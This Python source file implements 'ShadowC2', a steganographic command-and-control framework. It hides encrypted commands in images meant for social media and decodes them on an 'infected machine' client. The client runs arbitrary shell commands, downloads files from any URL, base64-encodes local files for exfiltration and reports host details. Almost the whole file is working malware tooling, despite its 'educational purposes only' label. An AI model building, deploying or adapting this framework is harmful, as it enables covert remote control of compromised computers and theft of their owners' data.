#!/usr/bin/env python3
"""
ShadowC2 - Steganography-based Command & Control Framework
Hides C2 commands inside images posted on social media
Educational purposes only
"""

import os
import sys
import base64
import hashlib
import time
import json
from io import BytesIO
from PIL import Image
import requests
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2
import argparse

class StegoEncoder:
    """Encode/decode messages in images using LSB steganography"""
    
    @staticmethod
    def encode_message(image_path, message, output_path):
        """Hide message in image using LSB"""
        img = Image.open(image_path)
        img = img.convert('RGB')
        
        # Convert message to binary
        binary_message = ''.join(format(ord(c), '08b') for c in message)
        binary_message += '1111111111111110'  # End delimiter
        
        pixels = list(img.getdata())
        
        if len(binary_message) > len(pixels) * 3:
            raise ValueError("Message too large for image")
        
        new_pixels = []
        msg_index = 0
        
        for pixel in pixels:
            r, g, b = pixel
            
            if msg_index < len(binary_message):
                r = (r & 0xFE) | int(binary_message[msg_index])
                msg_index += 1
            
            if msg_index < len(binary_message):
                g = (g & 0xFE) | int(binary_message[msg_index])
                msg_index += 1
            
            if msg_index < len(binary_message):
                b = (b & 0xFE) | int(binary_message[msg_index])
                msg_index += 1
            
            new_pixels.append((r, g, b))
        
        stego_img = Image.new('RGB', img.size)
        stego_img.putdata(new_pixels)
        stego_img.save(output_path)
        
        return output_path
    
    @staticmethod
    def decode_message(image_path):
        """Extract hidden message from image"""
        img = Image.open(image_path)
        img = img.convert('RGB')
        
        pixels = list(img.getdata())
        binary_message = ''
        
        for pixel in pixels:
            r, g, b = pixel
            binary_message += str(r & 1)
            binary_message += str(g & 1)
            binary_message += str(b & 1)
        
        # Find delimiter
        delimiter = '1111111111111110'
        end_index = binary_message.find(delimiter)
        
        if end_index == -1:
            return None
        
        binary_message = binary_message[:end_index]
        
        # Convert binary to text
        message = ''
        for i in range(0, len(binary_message), 8):
            byte = binary_message[i:i+8]
            if len(byte) == 8:
                message += chr(int(byte, 2))
        
        return message


class CryptoHandler:
    """Handle encryption/decryption of C2 commands"""
    
    def __init__(self, password):
        self.key = self._derive_key(password)
        self.cipher = Fernet(self.key)
    
    def _derive_key(self, password):
        """Derive encryption key from password"""
        kdf = PBKDF2(
            algorithm=hashes.SHA256(),
            length=32,
            salt=b'shadowc2_salt_v1',
            iterations=100000,
        )
        key = base64.urlsafe_b64encode(kdf.derive(password.encode()))
        return key
    
    def encrypt(self, message):
        """Encrypt message"""
        return self.cipher.encrypt(message.encode()).decode()
    
    def decrypt(self, encrypted_message):
        """Decrypt message"""
        return self.cipher.decrypt(encrypted_message.encode()).decode()


class C2Server:
    """Command & Control Server"""
    
    def __init__(self, password):
        self.crypto = CryptoHandler(password)
        self.command_queue = []
    
    def create_c2_image(self, command, base_image, output_image):
        """Create steganographic C2 image"""
        
        # Create command payload
        payload = {
            'timestamp': int(time.time()),
            'command': command,
            'id': hashlib.sha256(command.encode()).hexdigest()[:8]
        }
        
        # Encrypt payload
        encrypted_payload = self.crypto.encrypt(json.dumps(payload))
        
        # Encode in image
        print(f"[*] Encoding command: {command}")
        StegoEncoder.encode_message(base_image, encrypted_payload, output_image)
        print(f"[+] C2 image created: {output_image}")
        
        return output_image
    
    def generate_meme_image(self, text, output_path):
        """Generate a basic meme image as cover"""
        img = Image.new('RGB', (800, 600), color=(73, 109, 137))
        img.save(output_path)
        print(f"[+] Generated cover image: {output_path}")
        return output_path


class C2Client:
    """C2 Client (Infected Machine)"""
    
    def __init__(self, password):
        self.crypto = CryptoHandler(password)
        self.last_command_id = None
    
    def check_for_commands(self, image_path):
        """Check image for hidden commands"""
        try:
            # Extract hidden message
            encrypted_payload = StegoEncoder.decode_message(image_path)
            
            if not encrypted_payload:
                return None
            
            # Decrypt payload
            payload_json = self.crypto.decrypt(encrypted_payload)
            payload = json.loads(payload_json)
            
            # Check if already processed
            if payload['id'] == self.last_command_id:
                return None
            
            self.last_command_id = payload['id']
            
            return payload['command']
        
        except Exception as e:
            print(f"[-] Error decoding command: {e}")
            return None
    
    def execute_command(self, command):
        """Execute C2 command"""
        print(f"[!] Executing command: {command}")
        
        # Parse command
        parts = command.split()
        cmd_type = parts[0].lower()
        
        if cmd_type == 'shell':
            # Execute shell command
            import subprocess
            result = subprocess.run(' '.join(parts[1:]), 
                                   shell=True, 
                                   capture_output=True,
                                   text=True)
            return result.stdout + result.stderr
        
        elif cmd_type == 'download':
            # Download file
            url = parts[1]
            filename = parts[2] if len(parts) > 2 else 'downloaded_file'
            response = requests.get(url)
            with open(filename, 'wb') as f:
                f.write(response.content)
            return f"Downloaded to {filename}"
        
        elif cmd_type == 'exfil':
            # Exfiltrate file
            filepath = parts[1]
            with open(filepath, 'rb') as f:
                data = base64.b64encode(f.read()).decode()
            return data
        
        elif cmd_type == 'sleep':
            # Sleep for specified seconds
            duration = int(parts[1])
            time.sleep(duration)
            return f"Slept for {duration} seconds"
        
        elif cmd_type == 'info':
            # System information
            import platform
            info = {
                'hostname': platform.node(),
                'os': platform.system(),
                'release': platform.release(),
                'architecture': platform.machine(),
            }
            return json.dumps(info, indent=2)
        
        else:
            return f"Unknown command: {cmd_type}"
    
    def simulate_social_media_check(self, image_url):
        """Simulate checking social media for C2 images"""
        print(f"[*] Checking {image_url} for commands...")
        
        # Download image
        response = requests.get(image_url)
        
        with open('temp_c2_image.png', 'wb') as f:
            f.write(response.content)
        
        # Check for commands
        command = self.check_for_commands('temp_c2_image.png')
        
        os.unlink('temp_c2_image.png')
        
        return command


def demo_server():
    """Demo C2 server functionality"""
    print("="*60)
    print("ShadowC2 Server - Steganographic C&C Framework")
    print("="*60)
    
    password = "super_secret_password_123"
    server = C2Server(password)
    
    # Generate cover image
    cover_image = "cover_meme.png"
    server.generate_meme_image("Just a normal meme", cover_image)
    
    # Create C2 command images
    commands = [
        "info",
        "shell whoami",
        "sleep 5",
    ]
    
    for i, cmd in enumerate(commands):
        output_image = f"c2_image_{i}.png"
        server.create_c2_image(cmd, cover_image, output_image)
    
    print("\n[+] C2 images ready for posting to social media!")


def demo_client():
    """Demo C2 client functionality"""
    print("="*60)
    print("ShadowC2 Client - Checking for Commands")
    print("="*60)
    
    password = "super_secret_password_123"
    client = C2Client(password)
    
    # Check each C2 image
    for i in range(3):
        image_path = f"c2_image_{i}.png"
        
        if not os.path.exists(image_path):
            print(f"[-] Image not found: {image_path}")
            continue
        
        print(f"\n[*] Checking {image_path}...")
        command = client.check_for_commands(image_path)
        
        if command:
            print(f"[+] Found command: {command}")
            result = client.execute_command(command)
            print(f"[+] Result:\n{result}")
        else:
            print("[-] No commands found")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="ShadowC2 - Steganographic C2 Framework")
    parser.add_argument("--mode", choices=['server', 'client'], required=True,
                       help="Run as server or client")
    parser.add_argument("--password", default="super_secret_password_123",
                       help="Encryption password")
    parser.add_argument("--command", help="Command to encode (server mode)")
    parser.add_argument("--image", help="Image to encode/decode")
    parser.add_argument("--output", help="Output image path")
    
    args = parser.parse_args()
    
    if args.mode == 'server':
        if args.command and args.image and args.output:
            server = C2Server(args.password)
            server.create_c2_image(args.command, args.image, args.output)
        else:
            demo_server()
    
    elif args.mode == 'client':
        if args.image:
            client = C2Client(args.password)
            command = client.check_for_commands(args.image)
            if command:
                print(f"[+] Command found: {command}")
                result = client.execute_command(command)
                print(f"[+] Result: {result}")
            else:
                print("[-] No commands found")
        else:
            demo_client()
